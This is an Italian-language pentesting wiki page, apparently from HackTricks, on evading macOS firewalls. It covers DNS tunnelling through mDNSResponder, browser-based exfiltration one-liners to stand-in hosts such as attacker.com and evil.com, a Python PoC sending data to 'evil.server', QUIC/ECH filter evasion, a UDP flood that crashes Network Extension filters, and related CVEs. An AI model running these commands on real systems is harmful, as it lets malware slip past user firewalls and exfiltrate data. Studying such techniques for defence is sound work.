# <span class="translation-source-anchor" id="macos-bypassing-firewalls"></span>Aggirare i firewall di macOS

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="found-techniques"></span>Tecniche individuate

Le seguenti tecniche hanno funzionato con alcune app firewall per macOS.

### <span class="translation-source-anchor" id="abusing-whitelist-names"></span>Sfruttare i nomi delle applicazioni autorizzate

- Ad esempio, chiamare il malware con nomi di processi macOS noti, come **`launchd`**

### <span class="translation-source-anchor" id="synthetic-click"></span>Click sintetico

- Se il firewall chiede l'autorizzazione all'utente, fare in modo che il malware **faccia clic su Consenti**

### <span class="translation-source-anchor" id="use-apple-signed-binaries"></span>**Usare binari firmati da Apple**

- Come **`curl`**, ma anche altri come **`whois`**

### <span class="translation-source-anchor" id="well-known-apple-domains"></span>Domini Apple noti

Il firewall potrebbe consentire le connessioni a domini Apple noti, come **`apple.com`** o **`icloud.com`**. E iCloud potrebbe essere usato come C2.

### <span class="translation-source-anchor" id="generic-bypass"></span>Aggiramento generico

Alcune idee da provare per aggirare i firewall

### <span class="translation-source-anchor" id="check-allowed-traffic"></span>Verificare il traffico consentito

Conoscere il traffico consentito aiuta a individuare i domini potenzialmente autorizzati o le applicazioni che possono accedervi

```bash
lsof -i TCP -sTCP:ESTABLISHED
```

### <span class="translation-source-anchor" id="abusing-dns"></span>Sfruttare il DNS

Su macOS, un processo **non** comunica direttamente con il server DNS. La risoluzione dei nomi passa tramite **XPC** da **`mDNSResponder`** (`/usr/sbin/mDNSResponder`), un demone di sistema firmato da Apple. Di conseguenza, ogni richiesta di risoluzione esce dalla macchina come traffico **proveniente da `mDNSResponder`** , anziché dal processo che l'ha generata. Per questo i firewall tendono a fidarsi incondizionatamente di quel demone: negargli l'accesso interromperebbe la risoluzione dei nomi nell'intero sistema.<sup>[[1]](#references)</sup>

Questo fa del DNS un canale che rimane aperto anche quando il firewall blocca le connessioni socket del malware:<sup>[[1]](#references)</sup>

1. Il malware prova a connettersi a `evil.com`. La sua connessione in uscita **diretta** viene esaminata dal firewall e **bloccata**.
2. Il malware invece chiede a `mDNSResponder` di **risolvere** `evil.com` tramite XPC.
3. Il firewall esamina la query risultante, riconosce come mittente il resolver attendibile firmato da Apple e **la consente**.
4. La query raggiunge il server DNS e, se l'attaccante gestisce il server autorevole per `evil.com`, controlla entrambi gli estremi dello scambio.

Poiché l'attaccante controlla quella zona, non è mai necessaria alcuna «connessione»: i dati vengono esfiltrati all'interno delle **etichette interrogate** (ad es. `<encoded-chunk>.evil.com`) e i comandi tornano all'interno dei **record di risposta** (TXT, A, CNAME…), secondo il classico tunnelling DNS che sfrutta un processo completamente autorizzato.

Qualsiasi processo senza privilegi può interagire direttamente con il demone: è un modo semplice per verificare che il percorso sia aperto:

```bash
# resolution is performed by mDNSResponder on the caller's behalf
dns-sd -G v4v6 evil.com
```

### <span class="translation-source-anchor" id="via-browser-apps"></span>Tramite le app del browser

- **oascript**

```applescript
tell application "Safari"
    run
    tell application "Finder" to set visible of process "Safari" to false
    make new document
    set the URL of document 1 to "https://attacker.com?data=data%20to%20exfil
end tell
```

- Google Chrome

```bash
"Google Chrome" --crash-dumps-dir=/tmp --headless "https://attacker.com?data=data%20to%20exfil"
```

- Firefox

```bash
firefox-bin --headless "https://attacker.com?data=data%20to%20exfil"
```

- Safari

```bash
open -j -a Safari "https://attacker.com?data=data%20to%20exfil"
```

### <span class="translation-source-anchor" id="via-processes-injections"></span>Tramite iniezione nei processi

Se puoi **iniettare codice in un processo** autorizzato a connettersi a qualsiasi server, puoi aggirare le protezioni del firewall:


{{#ref}}
macos-proces-abuse/
{{#endref}}

---

## <span class="translation-source-anchor" id="recent-macos-firewall-bypass-vulnerabilities-2023-2025"></span>Vulnerabilità recenti che aggirano il firewall di macOS (2023-2025)

### <span class="translation-source-anchor" id="web-content-filter-screen-time-bypass--cve-2024-44206"></span>Aggiramento del filtro dei contenuti web (Tempo di utilizzo) – **CVE-2024-44206**
Nel luglio 2024 Apple ha corretto un bug critico in Safari/WebKit che comprometteva il «Filtro dei contenuti web» a livello di sistema, usato dai controlli parentali di Tempo di utilizzo.
Un URI appositamente creato (ad esempio, con «://» codificato due volte nell'URL) non viene riconosciuto dall'ACL di Tempo di utilizzo, ma viene accettato da WebKit, perciò la richiesta viene inviata senza filtri. Di conseguenza, qualsiasi processo in grado di aprire un URL (incluso il codice in sandbox o non firmato) può raggiungere domini esplicitamente bloccati dall'utente o da un profilo MDM.<sup>[[2]](#references)</sup>

Test pratico (sistema non aggiornato):

```bash
open "http://attacker%2Ecom%2F./"   # should be blocked by Screen Time
# if the patch is missing Safari will happily load the page
```

### <span class="translation-source-anchor" id="packet-filter-pf-rule-ordering-bug-in-early-macos-14-sonoma"></span>Bug nell'ordine delle regole del Packet Filter (PF) nelle prime versioni di macOS 14 «Sonoma»
Durante il ciclo beta di macOS 14, Apple ha introdotto una regressione nel wrapper in spazio utente attorno a **`pfctl`**.
Le regole aggiunte con la parola chiave `quick` (usata da molti kill switch VPN) venivano ignorate senza avviso, causando perdite di traffico anche quando l'interfaccia grafica della VPN o del firewall indicava *bloccato*. Il bug è stato confermato da diversi fornitori di VPN e corretto nella RC 2 (build 23A344).<sup>[[6]](#references)</sup>

Verifica rapida delle perdite:

```bash
pfctl -sr | grep quick       # rules are present…
sudo tcpdump -n -i en0 not port 53   # …but packets still leave the interface
```

### <span class="translation-source-anchor" id="abusing-apple-signed-helper-services-legacy--pre-macos-112"></span>Abuso dei servizi helper firmati da Apple (obsoleto – prima di macOS 11.2)
Prima di macOS 11.2, **`ContentFilterExclusionList`** consentiva a circa 50 binari Apple, come **`nsurlsessiond`** e l'App Store, di aggirare tutti i firewall con filtro dei socket implementati con il framework Network Extension (LuLu, Little Snitch, ecc.).
Il malware poteva semplicemente avviare un processo escluso, oppure iniettarvi codice, e incanalare il proprio traffico attraverso il socket già autorizzato. Apple ha rimosso completamente l'elenco di esclusione in macOS 11.2, ma la tecnica è ancora rilevante sui sistemi che non possono essere aggiornati.<sup>[[3]](#references)</sup>

Esempio di proof of concept (prima della 11.2):

```python
import subprocess, socket
# Launch excluded App Store helper (path collapsed for clarity)
subprocess.Popen(['/System/Applications/App\\ Store.app/Contents/MacOS/App Store'])
# Connect through the inherited socket
s = socket.create_connection(("evil.server", 443))
s.send(b"exfil...")
```

### <span class="translation-source-anchor" id="quicech-to-evade-network-extension-domain-filters-macos-12"></span>QUIC/ECH per eludere i filtri di dominio di Network Extension (macOS 12+)
I provider NEFilter Packet/Data si basano su SNI/ALPN del TLS ClientHello. Con **HTTP/3 su QUIC (UDP/443)** e **Encrypted Client Hello (ECH)** , l’SNI rimane cifrato, NetExt non può analizzare il flusso e spesso le regole basate sul nome host adottano un comportamento permissivo in caso di errore, consentendo al malware di raggiungere domini bloccati senza passare dal DNS.<sup>[[5]](#references)</sup>

PoC minimo:

```bash
# Chrome/Edge – force HTTP/3 and ECH
/Applications/Google\ Chrome.app/Contents/MacOS/Google\ Chrome \
  --enable-quic --origin-to-force-quic-on=attacker.com:443 \
  --enable-features=EncryptedClientHello --user-data-dir=/tmp/h3test \
  https://attacker.com/payload

# cURL 8.10+ built with quiche
curl --http3-only https://attacker.com/payload
```

Se QUIC/ECH è ancora abilitato, questa è una semplice via per eludere i filtri basati sul nome host.

### <span class="translation-source-anchor" id="macos-15-sequoia-network-extension-instability-20242025"></span>Instabilità di Network Extension su macOS 15 “Sequoia” (2024–2025)
Le prime build 15.0/15.1 mandano in crash i filtri di terze parti di **Network Extension** (LuLu, Little Snitch, Defender, SentinelOne, ecc.). Quando il filtro si riavvia, macOS elimina le regole sul flusso e molti prodotti adottano un comportamento permissivo in caso di errore. Inondare il filtro con migliaia di brevi flussi UDP (o forzare QUIC/ECH) può provocare ripetutamente il crash e creare una finestra per C2/esfiltrazione, mentre l’interfaccia grafica continua a indicare che il firewall è in esecuzione.<sup>[[4]](#references)</sup>

Riproduzione rapida (ambiente di laboratorio sicuro):

```bash
# create many short UDP flows to exhaust NE filter queues
python3 - <<'PY'
import socket, os
for i in range(5000):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.sendto(b'X'*32, ('1.1.1.1', 53))
PY
# watch for NetExt crash / reconnect loop
log stream --predicate 'subsystem == "com.apple.networkextension"' --style syslog
```

---

## <span class="translation-source-anchor" id="tooling-tips-for-modern-macos"></span>Suggerimenti sugli strumenti per le versioni moderne di macOS

1. Esamina le regole PF attualmente generate dai firewall con interfaccia grafica:
   ```bash
   sudo pfctl -a com.apple/250.ApplicationFirewall -sr
   ```
2. Elenca i binari che dispongono già del diritto *outgoing-network* (utile per sfruttarlo):
   ```bash
   codesign -d --entitlements :- /path/to/bin 2>/dev/null \
       | plutil -extract com.apple.security.network.client xml1 -o - -
   ```
3. Registra in modo programmatico il tuo filtro dei contenuti Network Extension in Objective-C/Swift.  
   Nel codice sorgente di **LuLu** di Patrick Wardle è disponibile una PoC minima senza privilegi di root, che inoltra i pacchetti a un socket locale.

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [DEF CON 26 - Patrick Wardle - Fire & Ice: creare e aggirare i firewall di macOS](https://www.youtube.com/watch?v=UlT5KFTMn2k)
- [2] [La vulnerabilità del filtro dei contenuti web di Apple consente l’accesso senza restrizioni ai contenuti bloccati (CVE-2024-44206) - Nosebeard Labs](https://nosebeard.co/advisories/nbl-001.html)
- [3] [Apple rimuove una funzione di macOS che consentiva alle app di aggirare la sicurezza del firewall - The Hacker News](https://thehackernews.com/2021/01/apple-removes-macos-feature-that.html)
- [4] [I prodotti di sicurezza informatica smettono di funzionare dopo l’aggiornamento a macOS Sequoia - SecurityWeek](https://www.securityweek.com/cybersecurity-products-conking-out-after-macos-sequoia-update/)
- [5] [Usa la protezione di rete per impedire le connessioni di macOS a siti dannosi - Microsoft Defender for Endpoint | Microsoft Learn](https://learn.microsoft.com/en-us/defender-endpoint/network-protection-macos)
- [6] [Corretto un bug del firewall di macOS 14 Sonoma! - Blog di Mullvad VPN](https://mullvad.net/en/blog/2023/9/22/macos-14-sonoma-firewall-bug-fixed)

{{#include ../../banners/hacktricks-training.md}}
